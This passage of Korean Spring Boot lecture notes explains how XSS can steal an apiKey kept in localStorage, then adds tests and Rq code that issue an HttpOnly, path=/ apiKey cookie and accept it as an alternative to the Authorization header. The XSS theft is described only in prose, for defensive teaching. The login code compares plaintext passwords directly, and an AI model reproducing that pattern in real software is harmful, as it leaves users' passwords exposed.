5. **11번 회원**이 로그인 **전에** 5번 글을 봅니다. 브라우저에서 악성 코드가 실행되지만, 로컬 스토리지에 apiKey가 없으므로 아무것도 전송되지 않습니다.
6. **1번 회원**이 로그인 **후** 5번 글을 봅니다. 악성 코드가 실행되어 1번 회원의 apiKey가 해커 서버로 전송됩니다.
7. **7번**, **9번 회원**도 로그인한 상태로 5번 글을 보고, 같은 일이 일어납니다.
8. 이제 해커는 훔친 apiKey로 `Authorization: Bearer {apiKey}` 헤더를 만들어 **1번·7번·9번 회원을 사칭**할 수 있습니다.

핵심은, 서버 쪽 인증 로직(40강까지 만든 `Rq.getActor`)이 아무리 정확해도 **apiKey 자체가 자바스크립트로 읽히는 곳에 있으면** XSS 한 번으로 털린다는 점입니다. 44~46강에서 이 문제를 쿠키, 특히 HttpOnly 쿠키로 푸는 방법을 봅니다.

## 44강: 쿠키는 fetch할 때 자동으로 헤더에 들어간다 (커밋 없음)

apiKey를 보관할 또 다른 장소가 **쿠키**입니다. 로컬 스토리지와 비교하면 다음과 같습니다.

| 구분 | 쿠키 | 로컬 스토리지 |
|---|---|---|
| 프론트엔드(JS)에서 조작 | 가능 (단, HttpOnly 쿠키는 불가능) | 가능 |
| 백엔드에서 조작 | 가능 (`Set-Cookie` 응답 헤더) | 불가능 |
| 요청 시 전송 | **브라우저가 자동으로** `Cookie` 헤더에 넣어 보냄 | 직접 꺼내서 헤더에 넣어야 함 |
| 용량 | 4KB | 5~10MB |
| 만료 기간 | 설정 가능 | 영구 보존 |
| 도메인 제한 | 설정 가능 | 도메인별로 분리 |
| XSS 보안 | HttpOnly 플래그를 걸면 JS에서 접근 불가 | JS에서 자유롭게 접근 |

쿠키의 가장 큰 특징은 **자동 전송**입니다. 서버가 `Set-Cookie` 헤더로 쿠키를 만들어 두면, 그 뒤로 브라우저는 `fetch()`나 `XMLHttpRequest` 요청마다 쿠키 값을 `Cookie` 헤더에 알아서 넣어 보냅니다. 개발자가 헤더를 따로 만들 필요가 없습니다.

```js
// 쿠키에 저장한 경우: 이것만으로 쿠키의 apiKey가 함께 전송됨
const response = await fetch("http://localhost:8080/api/v1/posts/1", {
  credentials: "include", // 백엔드와 프론트엔드의 도메인이 다를 때도 쿠키가 전송되도록
});

// 로컬 스토리지에 저장한 경우: 직접 꺼내서 헤더에 넣어야 함
const apiKey = localStorage.getItem("apiKey");
const response = await fetch("http://localhost:8080/api/v1/posts/1", {
    headers: {
        Authorization: `Bearer ${apiKey}`
    }
});
```

## 45강: 쿠키 자동 전송 확인하기 (커밋 없음)

44강에서 말한 "쿠키는 자동으로 전송된다"를 CodePen 예제와 크롬 개발자 도구로 직접 확인합니다.

- 개발자 도구 **Application 탭 → Cookies**에서 현재 페이지의 쿠키를 봅니다.
- `쿠키 설정` 버튼을 누르기 전에는 `myCookie` 쿠키가 없고, 누르면 `myCookie`가 생깁니다.
- `전송` 버튼(일반 form 전송)을 누르고 Network 탭에서 요청을 보면, 따로 아무것도 하지 않았는데 **모든 쿠키가 `Cookie` 요청 헤더에 들어가 있습니다.**
- `전송2` 버튼(`fetch` 전송)도 마찬가지로 모든 쿠키가 `Cookie` 헤더에 자동으로 들어갑니다.

즉 form이든 fetch든, 브라우저가 보내는 요청에는 쿠키가 따라붙습니다. apiKey를 쿠키에 넣으면 프론트엔드가 요청마다 헤더를 붙이는 코드가 필요 없어집니다.

## 46강: HttpOnly 쿠키 (커밋 없음)

쿠키를 만들 때 **`HttpOnly` 옵션**을 걸 수 있습니다. HttpOnly 쿠키는 **자바스크립트로 접근할 수 없는 쿠키**입니다. 금고에 넣어 둔 물건처럼, JS 코드(`document.cookie` 등)로는 값을 꺼낼 수 없습니다.

- 그래서 42~43강의 XSS 스크립트가 실행되더라도 HttpOnly 쿠키에 든 apiKey는 **읽어 갈 수 없습니다.**
- 그런데도 브라우저는 이 쿠키를 **여전히 자동으로 서버에 보내 줍니다.** 읽을 수는 없지만 쓰이기는 합니다.
- 로그인 토큰처럼 보안이 중요한 값을 저장하기에 알맞습니다.

정리하면 apiKey를 HttpOnly 쿠키에 두는 이유는 한 줄입니다.

> **HttpOnly 쿠키 = 로컬 스토리지의 영속성 + 쿠키의 자동 전송 + XSS 보안**

스프링부트 서버는 인증정보를 보통 두 가지 경로로 받습니다.

- **`Authorization` 헤더**: 주로 앱에서 씁니다. 앱은 브라우저가 아니어서 대부분 쿠키가 동작하지 않기 때문입니다. 40강까지 만든 방식입니다.
- **쿠키**: 주로 웹(브라우저)에서 씁니다.

## 47강: Authorization 헤더와 쿠키를 둘 다 받자 (커밋 없음)

46강의 두 경로 중 하나만 고를 필요는 없습니다. 서버는 **`Authorization` 헤더와 쿠키 둘 다에서 인증정보를 받을 수 있게** 만드는 것이 좋습니다.

- 앱(모바일·데스크톱)에서는 쿠키가 제대로 동작하지 않는 경우가 많아 `Authorization` 헤더를 써야 합니다.
- 웹(브라우저)에서는 쿠키가 자동으로 전송되므로 쿠키가 편리합니다.
- 둘 다 지원하면 앱과 웹 모두에서 쓸 수 있는 API가 됩니다.

이후 강의는 이 방향으로 코드를 바꿉니다. 로그인할 때 apiKey 쿠키를 만들어 주고(48~49강), 인증할 때 `Authorization` 헤더가 없으면 쿠키에서 apiKey를 찾습니다(51강).

## 48강: 로그인 성공 시 apiKey 쿠키 만들기

47강에서 정한 방향의 첫 단계입니다. 지금까지 로그인 API(`POST /api/v1/members/login`, 20강)는 apiKey를 **응답 본문(JSON)** 에만 담아 돌려줬습니다. 프론트엔드는 이 값을 받아 직접 저장해야 했습니다. 이제 서버가 로그인 성공 시 응답에 **`Set-Cookie` 헤더**를 실어 보내서, 브라우저가 apiKey 쿠키를 스스로 저장하게 만듭니다. 서버가 쿠키를 만들 수 있다는 점은 44강 비교표에서 본 "백엔드에서 조작 가능"에 해당합니다.

쿠키를 만들려면 응답 객체가 필요합니다. 스프링 MVC는 **요청 하나마다 `HttpServletRequest`(받은 편지)와 `HttpServletResponse`(보낼 편지)를 한 쌍씩** 만듭니다. 이번 강에서는 그중 `HttpServletResponse`에 쿠키를 추가합니다.

48강은 커밋 세 개로 나뉩니다. 로그인 테스트에 "apiKey 쿠키가 있어야 한다"를 먼저 추가하고(040), 컨트롤러에서 `HttpServletResponse`로 쿠키를 만들어 통과시킨 뒤(041), 쿠키 만드는 코드를 `Rq`로 옮겨 정리합니다(042).

### 커밋 040: 로그인 테스트에 apiKey 쿠키 검사 추가 (48강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | 로그인 테스트(`t2`) 끝에 "응답에 `apiKey` 쿠키가 있고 값이 회원의 apiKey와 같다"는 검사 추가 |

구현보다 기대 동작을 먼저 테스트로 적는 커밋입니다. 로그인 API는 아직 쿠키를 만들지 않으므로 이 시점에는 로그인 테스트가 실패합니다(다음 커밋 041에서 통과시킵니다).

#### 코드 상세 설명

> 줄 번호는 040 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberControllerTest.java`**

```java
 5  import jakarta.servlet.http.Cookie;
...
18  import static org.assertj.core.api.Assertions.assertThat;
...
66      @Test
67      @DisplayName("로그인")
68      void t2() throws Exception {
...
96                  .andExpect(jsonPath("$.data.apiKey").value(member.getApiKey()))
97                  .andExpect(
98                          result -> {
99                              Cookie apiKeyCookie = result.getResponse().getCookie("apiKey");
100                             assertThat(apiKeyCookie.getValue()).isEqualTo(member.getApiKey());
101                         }
102                 );
```

- **[5]** `jakarta.servlet.http.Cookie`: 서블릿 표준의 쿠키 클래스입니다. 이름(`getName`)과 값(`getValue`), 경로·HttpOnly 같은 속성을 가집니다.
- **[18]** AssertJ의 `assertThat`을 씁니다. `jsonPath`처럼 미리 만들어진 매처가 없는 값(여기서는 쿠키)을 직접 꺼내 비교할 때 편합니다.
- **[96]** 기존 검사는 그대로 둡니다. apiKey는 계속 **응답 본문에도** 담겨 나갑니다. 쿠키를 쓰지 않는 앱 같은 클라이언트를 위해서입니다(47강).
- **[97~102]** `andExpect`에는 `jsonPath(...)` 같은 미리 만든 검사 말고도 **람다로 직접 검사**를 넣을 수 있습니다. 람다가 받는 `result`는 요청·응답 전체를 담은 `MvcResult`입니다.
- **[99]** `result.getResponse()`로 MockMvc의 응답 객체를 얻고, `getCookie("apiKey")`로 응답이 만든 `apiKey` 쿠키를 꺼냅니다. 서버가 `Set-Cookie`로 보낸 쿠키가 여기에 잡힙니다. 쿠키가 없으면 `null`이 돌아옵니다.
- **[100]** 쿠키 값이 DB에 있는 회원(`user1`)의 apiKey와 같아야 합니다.

**테스트 결과**: `./gradlew test` 23개 중 1개 실패

- 실패: `ApiV1MemberControllerTest > 로그인`

### 커밋 041: 로그인 성공 시 `HttpServletResponse`로 apiKey 쿠키 생성 (48강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | `login` 메서드가 `HttpServletResponse`를 받아, 아이디·비밀번호 확인 후 `apiKey` 쿠키를 응답에 추가 |

로그인에 성공하면 응답에 `Set-Cookie: apiKey=...` 헤더가 실려 나갑니다. 040에서 추가한 쿠키 검사를 통과시키는 커밋입니다.

#### 코드 상세 설명

> 줄 번호는 041 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberController.java`**

```java
11  import jakarta.servlet.http.Cookie;
12  import jakarta.servlet.http.HttpServletResponse;
...
77      @PostMapping("/login")
78      @Transactional(readOnly = true)
79      public RsData<MemberLoginResBody> login(
80              @RequestBody @Valid MemberLoginReqBody reqBody,
81              HttpServletResponse response
82      ) {
83          Member member = memberService.findByUsername(reqBody.username())
84                  .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 아이디입니다."));
85
86          if (!member.getPassword().equals(reqBody.password()))
87              throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");
88
89          response.addCookie(new Cookie("apiKey", member.getApiKey()));
90
91          return new RsData<>(
```

- **[81]** 컨트롤러 메서드의 파라미터에 `HttpServletResponse`를 적기만 하면, 스프링 MVC가 **지금 처리 중인 요청의 응답 객체**를 넣어 줍니다. 48강에서 본 것처럼 요청마다 `HttpServletRequest`(받은 편지)와 `HttpServletResponse`(보낼 편지)가 한 쌍씩 만들어지고, 그중 "보낼 편지"를 받는 셈입니다.
- **[83~87]** 아이디·비밀번호 확인은 그대로입니다. 실패하면 예외가 나서 [89]까지 오지 않으므로, **로그인에 성공했을 때만** 쿠키가 만들어집니다.
- **[89]** `new Cookie("apiKey", member.getApiKey())`로 이름이 `apiKey`, 값이 회원의 apiKey인 쿠키를 만들고, `response.addCookie(...)`로 응답에 넣습니다. 서블릿 컨테이너는 이를 `Set-Cookie` 응답 헤더로 바꿔 보내고, 브라우저는 받은 쿠키를 저장했다가 이후 요청에 자동으로 붙입니다(44~45강).
- 아직 경로(`path`)나 `HttpOnly` 같은 속성은 지정하지 않았습니다. 이 부분은 49강에서 채웁니다.

**테스트 결과**: `./gradlew test` 전체 통과 (23개)

### 커밋 042: 쿠키 생성 코드를 `Rq.setCookie`로 옮김 (48강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `HttpServletResponse` 필드와 `setCookie(name, value)` 메서드 추가 |
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | `login`에서 `HttpServletResponse` 파라미터를 빼고 `rq.setCookie(...)` 호출로 바꿈 |

동작은 041과 같은 리팩토링입니다. 쿠키를 만드는 일은 로그인뿐 아니라 앞으로 다른 컨트롤러에서도 필요할 수 있으므로, 컨트롤러마다 `HttpServletResponse`를 받아 쿠키를 만드는 보일러플레이트 대신 `Rq`에 모아 둡니다. 31·34강에서 컨트롤러 공통 코드를 `Rq`로 모은 것과 같은 이유입니다.

#### 코드 상세 설명

> 줄 번호는 042 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
 6  import jakarta.servlet.http.Cookie;
 7  import jakarta.servlet.http.HttpServletRequest;
 8  import jakarta.servlet.http.HttpServletResponse;
...
12  @Component
13  @RequiredArgsConstructor
14  public class Rq {
15      private final MemberService memberService;
16      private final HttpServletRequest req;
17      private final HttpServletResponse resp;
...
37      public void setCookie(String name, String value) {
38          resp.addCookie(
39                  new Cookie(name, value)
40          );
41      }
42  }
```

- **[17]** `HttpServletRequest req`(16)와 나란히 `HttpServletResponse resp`를 주입받습니다. `Rq`는 `@Component`라서 애플리케이션 전체에 하나뿐인 객체인데, 35강에서 본 것처럼 이런 필드에는 **프록시**가 들어갑니다. 프록시는 호출될 때마다 **그 순간 처리 중인 요청의** 실제 응답 객체로 연결해 주므로, 여러 요청이 동시에 와도 각자 자기 응답에 쿠키가 들어갑니다.
- **[37~41]** `setCookie`는 041에서 컨트롤러에 있던 `addCookie(new Cookie(...))`를 그대로 옮긴 것입니다. 이름과 값만 받으므로 apiKey 말고 다른 쿠키에도 쓸 수 있습니다.

**② `ApiV1MemberController.java`**

```java
26      private final Rq rq;
...
79      public RsData<MemberLoginResBody> login(
80              @RequestBody @Valid MemberLoginReqBody reqBody
81      ) {
...
88          rq.setCookie("apiKey", member.getApiKey());
```

- **[79~81]** `HttpServletResponse` 파라미터가 빠져 041 이전 모양으로 돌아갔습니다.
- **[88]** 이미 주입받고 있던 `rq`(26)를 통해 쿠키를 만듭니다. 컨트롤러는 "apiKey 쿠키를 설정한다"는 의도만 드러내고, 서블릿 API를 어떻게 쓰는지는 `Rq`가 감춥니다.
- 이 커밋에서 `Cookie`, `HttpServletResponse` import(11~12줄)는 지우지 않아 쓰이지 않은 채 남아 있습니다. 동작에는 영향이 없습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (23개)

## 49강: 쿠키에 `path=/`, `HttpOnly` 설정 추가

48강에서 만든 apiKey 쿠키는 이름과 값만 정한 기본 쿠키였습니다. 46강에서 본 것처럼 apiKey는 XSS로 읽히지 않도록 **HttpOnly** 쿠키여야 합니다. 또 쿠키의 `path`를 정하지 않으면 브라우저는 쿠키를 만든 요청 주소(`/api/v1/members/login`)의 디렉터리 부분(`/api/v1/members`)을 경로로 삼아, 그 아래로 가는 요청에만 쿠키를 붙입니다. 글 API(`/api/v1/posts/...`) 같은 다른 경로에도 apiKey가 따라가게 하려면 `path`를 `/`로 정해야 합니다.

실제로 로그인 요청을 보내면 응답 헤더에 `Set-Cookie`가 들어 있고, Postman에서는 응답의 `Cookies` 탭에서 그 요청이 만든 쿠키를, `Cookies` 버튼에서 현재 저장된 쿠키를 자세히 볼 수 있습니다(안 보이면 팝업을 닫았다가 다시 열기).

49강은 커밋 두 개입니다. 테스트에 `path`와 `HttpOnly` 검사를 추가하고(043), `Rq.setCookie`에서 두 설정을 넣어 통과시킵니다(044).

### 커밋 043: 로그인 테스트에 쿠키 `path`·`HttpOnly` 검사 추가 (49강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | 로그인 테스트의 쿠키 검사에 "경로는 `/`", "HttpOnly여야 한다" 두 줄 추가 |

49강에서 쿠키에 넣을 두 속성을 먼저 테스트로 정합니다. `Rq.setCookie`는 아직 이 속성을 넣지 않으므로 이 시점에는 로그인 테스트가 실패하고, 다음 커밋 044에서 통과시킵니다.

#### 코드 상세 설명

> 줄 번호는 043 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberControllerTest.java`**

```java
97                  .andExpect(
98                          result -> {
99                              Cookie apiKeyCookie = result.getResponse().getCookie("apiKey");
100                             assertThat(apiKeyCookie.getValue()).isEqualTo(member.getApiKey());
101                             assertThat(apiKeyCookie.getPath()).isEqualTo("/");
102                             assertThat(apiKeyCookie.isHttpOnly()).isTrue();
103                         }
104                 );
```

- **[99~100]** 040에서 만든 검사입니다.
- **[101]** 쿠키 경로가 `/`여야 합니다. 그래야 로그인 주소(`/api/v1/members/...`)뿐 아니라 `/api/v1/posts/...` 등 **사이트의 모든 경로**로 가는 요청에 apiKey 쿠키가 붙습니다.
- **[102]** HttpOnly 쿠키여야 합니다. 46강에서 본 것처럼 자바스크립트로 읽을 수 없으므로, XSS 스크립트가 실행되어도 apiKey를 훔쳐 갈 수 없습니다.

**테스트 결과**: `./gradlew test` 23개 중 1개 실패

- 실패: `ApiV1MemberControllerTest > 로그인`

### 커밋 044: `Rq.setCookie`에서 `path=/`, `HttpOnly` 설정 (49강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `setCookie`가 쿠키를 만든 뒤 경로를 `/`로, HttpOnly를 `true`로 설정하고 응답에 추가 |

043에서 추가한 검사를 통과시킵니다. 48강에서 쿠키 생성을 `Rq.setCookie` 한곳으로 모아 두었기 때문에, 컨트롤러는 건드리지 않고 이 메서드만 고치면 됩니다.

#### 코드 상세 설명

> 줄 번호는 044 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
37      public void setCookie(String name, String value) {
38          Cookie cookie = new Cookie(name, value);
39          cookie.setPath("/");
40          cookie.setHttpOnly(true);
41
42          resp.addCookie(cookie);
43      }
```

- **[38]** 속성을 더 설정해야 하므로, 쿠키 객체를 바로 `addCookie`에 넘기지 않고 변수에 먼저 담습니다.
- **[39]** `setPath("/")`: 쿠키가 적용될 경로를 사이트 루트로 정합니다. 경로를 정하지 않으면 브라우저는 쿠키를 만든 요청 주소 기준의 경로(여기서는 `/api/v1/members`)를 써서, 글 API 같은 다른 경로에는 쿠키를 보내지 않습니다.
- **[40]** `setHttpOnly(true)`: 응답의 `Set-Cookie` 헤더에 `HttpOnly`가 붙습니다. 브라우저는 이 쿠키를 `document.cookie` 같은 자바스크립트 API에 보여 주지 않지만, 요청에는 계속 자동으로 실어 보냅니다(46강).
- **[42]** 설정을 마친 쿠키를 응답에 넣습니다. 로그인 응답 헤더는 `Set-Cookie: apiKey=...; Path=/; HttpOnly` 모양이 됩니다.

**테스트 결과**: `./gradlew test` 전체 통과 (23개)

## 50강: 이제 모든 요청에 apiKey 쿠키가 따라간다 (커밋 없음)

49강에서 apiKey 쿠키를 `path=/`로 만들었기 때문에, 한 번 로그인하고 나면 브라우저(또는 Postman)는 이 서버로 가는 **어떤 요청이든** `Cookie` 헤더에 apiKey를 실어 보냅니다. 글 목록 조회처럼 인증이 필요 없는 요청에도 마찬가지입니다.

하지만 아직 서버는 이 쿠키를 쓰지 않습니다. 지금 `Rq.getActor`는 `Authorization` 헤더만 보기 때문에, 쿠키만 있고 헤더가 없으면 여전히 "로그인 후 이용해주세요."(`401-1`)가 됩니다. 쿠키에서 apiKey를 꺼내 인증하는 일은 51강에서 합니다.

## 51강: 인증 시 Cookie 헤더에서도 apiKey 찾기

50강까지 오면 브라우저는 모든 요청에 apiKey 쿠키를 보내지만, 서버의 `Rq.getActor`는 `Authorization` 헤더만 읽습니다. 47강의 결론대로 **헤더와 쿠키 둘 다**에서 인증정보를 받도록 `getActor`를 고칩니다. `Authorization` 헤더가 있으면 지금처럼 헤더를 쓰고(앱), 없으면 `apiKey` 쿠키에서 찾습니다(웹).

51강은 커밋 두 개입니다. 쿠키만으로 "내 정보"(40강의 `GET /api/v1/members/me`)를 조회하는 테스트를 추가하고(045), `getActor`가 쿠키도 읽도록 구현합니다(046).

### 커밋 045: apiKey 쿠키로 내 정보 조회하는 테스트 추가 (51강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | `t4` "내 정보, with apiKey Cookie" 추가. `Authorization` 헤더 없이 `apiKey` 쿠키만 보내도 내 정보가 조회되어야 한다 |

`Rq.getActor`는 아직 `Authorization` 헤더만 읽으므로, 쿠키만 보낸 이 요청은 "로그인 후 이용해주세요."(`401-1`)가 되어 새 테스트가 실패합니다. 다음 커밋 046에서 통과시킵니다.

#### 코드 상세 설명

> 줄 번호는 045 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberControllerTest.java`**

```java
107     @Test
108     @DisplayName("내 정보")
109     void t3() throws Exception {
...
113         ResultActions resultActions = mvc
114                 .perform(
115                         get("/api/v1/members/me")
116                                 .header("Authorization", "Bearer " + actorApiKey)
117                 )
...
135     @Test
136     @DisplayName("내 정보, with apiKey Cookie")
137     void t4() throws Exception {
138         Member actor = memberService.findByUsername("user1").get();
139         String actorApiKey = actor.getApiKey();
140
141         ResultActions resultActions = mvc
142                 .perform(
143                         get("/api/v1/members/me")
144                                 .cookie(new Cookie("apiKey", actorApiKey))
145                 )
146                 .andDo(print());
147
148         Member member = memberService.findByUsername("user1").get();
149
150         resultActions
151                 .andExpect(handler().handlerType(ApiV1MemberController.class))
152                 .andExpect(handler().methodName("me"))
153                 .andExpect(status().isOk())
154                 .andExpect(jsonPath("$.resultCode").value("200-1"))
155                 .andExpect(jsonPath("$.msg").value("%s님의 정보입니다.".formatted(member.getName())))
...
160                 .andExpect(jsonPath("$.data.name").value(member.getName()));
161     }
```

- **[107~117]** 40강에서 만든 기존 "내 정보" 테스트 `t3`입니다. `Authorization: Bearer {apiKey}` 헤더로 인증합니다(앱 방식). 이 테스트는 그대로 두므로, 고친 뒤에도 **헤더 방식이 계속 동작하는지** 함께 확인됩니다.
- **[138~139]** `user1`의 apiKey를 꺼냅니다. 로그인했다면 브라우저에 쿠키로 저장되어 있을 값입니다.
- **[144]** `t3`과 유일하게 다른 줄입니다. 헤더 대신 `.cookie(new Cookie("apiKey", actorApiKey))`로 요청에 쿠키를 붙입니다. 브라우저가 로그인 후 저장한 apiKey 쿠키를 자동으로 실어 보내는 상황(웹 방식, 50강)을 흉내 낸 것입니다.
- **[150~160]** 기대 응답은 `t3`과 완전히 같습니다. 인증정보를 어디에 담아 보내든 결과는 같아야 한다는 뜻입니다.

**테스트 결과**: `./gradlew test` 24개 중 1개 실패

- 실패: `ApiV1MemberControllerTest > 내 정보, with apiKey Cookie`

### 커밋 046: `getActor`가 Authorization 헤더가 없으면 apiKey 쿠키에서 인증 (51강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `getActor`가 `Authorization` 헤더가 있으면 헤더에서, 없으면 `apiKey` 쿠키에서 apiKey를 얻도록 변경 |

이제 서버는 헤더(앱)와 쿠키(웹) 둘 다에서 인증정보를 받습니다(47강). 045에서 추가한 쿠키 테스트를 통과시키는 커밋입니다. `getActor`를 쓰는 모든 API(글 쓰기·수정·삭제, 내 정보 등)가 한꺼번에 쿠키 인증을 지원하게 됩니다.

#### 코드 상세 설명

> 줄 번호는 046 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
12  import java.util.Arrays;
...
21      public Member getActor() {
22          String apiKey;
23
24          String headerAuthorization = req.getHeader("Authorization");
25
26          if (headerAuthorization != null && !headerAuthorization.isBlank()) {
27              if (!headerAuthorization.startsWith("Bearer "))
28                  throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");
29
30              apiKey = headerAuthorization.substring("Bearer ".length()).trim();
31          } else {
32              apiKey = req.getCookies() == null ?
33                      "" :
34                      Arrays.stream(req.getCookies())
35                              .filter(cookie -> "apiKey".equals(cookie.getName()))
36                              .map(Cookie::getValue)
37                              .findFirst()
38                              .orElse("");
39          }
40
41          if (apiKey.isBlank())
42              throw new ServiceException("401-1", "로그인 후 이용해주세요.");
43
44          Member member = memberService
45                  .findByApiKey(apiKey)
46                  .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
```

- **[22]** 헤더에서 오든 쿠키에서 오든 결국 필요한 건 apiKey 하나입니다. 두 갈래에서 각각 값을 채울 변수를 먼저 선언합니다.
- **[26~30]** **`Authorization` 헤더가 있으면** 이전과 똑같이 처리합니다. `Bearer `로 시작하지 않으면 `401-2`, 맞으면 뒷부분을 apiKey로 씁니다. 이전에는 헤더가 없으면 곧바로 `401-1`을 던졌는데, 이제는 조건을 뒤집어 "헤더가 있을 때"의 처리만 이 블록에 둡니다. 헤더가 쿠키보다 **우선**합니다.
- **[31~39]** **헤더가 없으면 쿠키에서** 찾습니다.
  - **[32~33]** `req.getCookies()`는 요청에 쿠키가 하나도 없으면 빈 배열이 아니라 **`null`** 을 돌려줍니다. 그대로 스트림을 만들면 `NullPointerException`이 나므로, `null`이면 빈 문자열로 둡니다.
  - **[34~38]** 쿠키 배열을 스트림으로 바꿔(`Arrays.stream`) 이름이 `apiKey`인 쿠키만 남기고(`filter`), 그 값을 꺼내(`map(Cookie::getValue)`), 첫 번째 것을 고릅니다(`findFirst`). 없으면 `""`입니다. `"apiKey".equals(cookie.getName())`처럼 상수 쪽에서 `equals`를 부르면 이름이 `null`이어도 안전합니다.
- **[41~42]** 헤더에도 쿠키에도 apiKey가 없으면 `401-1`입니다. 예전 "헤더 없음" 검사가 이 자리로 옮겨 온 것입니다.
- **[44~46]** apiKey로 회원을 찾는 부분은 그대로입니다. 쿠키로 온 apiKey가 틀려도 `401-3`이 됩니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 헤더로 인증 (앱) | `GET /api/v1/members/me`, `Authorization: Bearer {apiKey}` | `200-1` 내 정보 |
| 쿠키로 인증 (웹) | `GET /api/v1/members/me`, `Cookie: apiKey={apiKey}` | `200-1` 내 정보 |
| 둘 다 없음 | `GET /api/v1/members/me` | `401-1` 로그인 후 이용해주세요. |

**테스트 결과**: `./gradlew test` 전체 통과 (24개)

## 52강: `getActor` 리팩토링, `getCookieValue`·`getHeader` 추가

51강에서 `getActor`가 쿠키도 읽게 되면서 메서드 안에 null 검사와 스트림 코드가 섞여 길어졌습니다. 동작은 그대로 두고 읽기 좋게 정리합니다. "쿠키 값 하나 꺼내기", "헤더 값 하나 꺼내기"는 앞으로도 자주 쓸 일이므로 `Rq`의 작은 메서드로 떼어 냅니다. 31·34강에서 `Rq`에 컨트롤러 공통 코드를 모았던 것과 같은 흐름입니다.

52강은 커밋 세 개입니다. `req.getCookies()`의 null 검사를 `Optional`로 바꾸고(047), 쿠키 값 꺼내는 부분을 `getCookieValue`로(048), 헤더 값 꺼내는 부분을 `getHeader`로(049) 옮깁니다.

### 커밋 047: 쿠키 배열의 null 검사를 `Optional`로 처리 (52강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `req.getCookies() == null ? ... : ...` 삼항 연산자를 `Optional.ofNullable(...).orElse(new Cookie[0])`로 바꾸고, 값이 빈 쿠키는 건너뛰는 `filter` 추가 |

51강에서 넣은 쿠키 읽기 코드를 한 줄의 스트림으로 정리하는 리팩토링입니다. 다음 커밋에서 이 부분을 메서드로 떼어 내기 쉬운 모양이 됩니다.

#### 코드 상세 설명

> 줄 번호는 047 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
12  import java.util.Arrays;
13  import java.util.Optional;
...
32          } else {
33              apiKey = Arrays.stream(Optional.ofNullable(req.getCookies()).orElse(new Cookie[0]))
34                      .filter(cookie -> "apiKey".equals(cookie.getName()))
35                      .map(Cookie::getValue)
36                      .filter(value -> value != null && !value.isBlank())
37                      .findFirst()
38                      .orElse("");
39          }
```

- **[33]** `Optional.ofNullable(x)`는 `x`가 `null`일 수도 있는 값을 감싸는 상자입니다. `.orElse(new Cookie[0])`는 "값이 `null`이면 길이 0인 쿠키 배열을 대신 써라"입니다. 쿠키가 없을 때도 빈 배열로 스트림을 만들 수 있으므로, 046의 `== null ? "" : ...` 분기가 사라집니다. 빈 배열이면 스트림에 아무것도 없어 결국 [38]의 `""`가 됩니다.
- **[36]** 새로 추가된 조건입니다. 이름이 `apiKey`여도 **값이 비어 있는 쿠키는 건너뜁니다.** 비어 있는 값을 apiKey로 골라 버리는 일을 막고, 같은 이름의 다른 쿠키가 있다면 값이 있는 쪽을 고르게 됩니다.
- 그 밖의 흐름(이름으로 거르기 → 값 꺼내기 → 첫 번째 → 없으면 `""`)은 046과 같습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (24개)

### 커밋 048: 쿠키 값 꺼내는 로직을 `Rq.getCookieValue`로 분리 (52강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `getCookieValue(name, defaultValue)` 메서드 추가, `getActor`는 이 메서드를 호출 |

`getActor` 안의 쿠키 스트림 코드를 "이름으로 쿠키 값 하나 꺼내기"라는 일반 메서드로 옮깁니다. 동작은 047과 같습니다.

#### 코드 상세 설명

> 줄 번호는 048 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
32          } else {
33              apiKey = getCookieValue("apiKey", "");
34          }
...
46      private String getCookieValue(String name, String defaultValue) {
47          return Arrays.stream(Optional.ofNullable(req.getCookies()).orElse(new Cookie[0]))
48                  .filter(cookie -> name.equals(cookie.getName()))
49                  .map(Cookie::getValue)
50                  .filter(value -> value != null && !value.isBlank())
51                  .findFirst()
52                  .orElse(defaultValue);
53      }
```

